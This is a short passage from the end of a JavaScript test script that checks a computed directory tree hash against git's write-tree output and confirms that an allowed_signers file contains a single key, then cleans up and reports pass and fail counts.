    check("disk tree id matches git's", diskTree(path.join(repo, ".pi"), "sha1")!.toString("hex") === g("write-tree", "--prefix=.pi/").trim());
    const real = path.join(HERE, "..", "allowed_signers");
    check("pi-code/allowed_signers: only Matt's key", fs.readFileSync(real, "utf8").split("\n").filter((l) => l && !l.startsWith("#")).length === 1);
    fs.rmSync(t, { recursive: true, force: true });
  });
}

console.log(`\n${pass} passed, ${fail} failed${SANDBOX ? " (sandbox half)" : ""}`);
process.exit(fail ? 1 : 0);
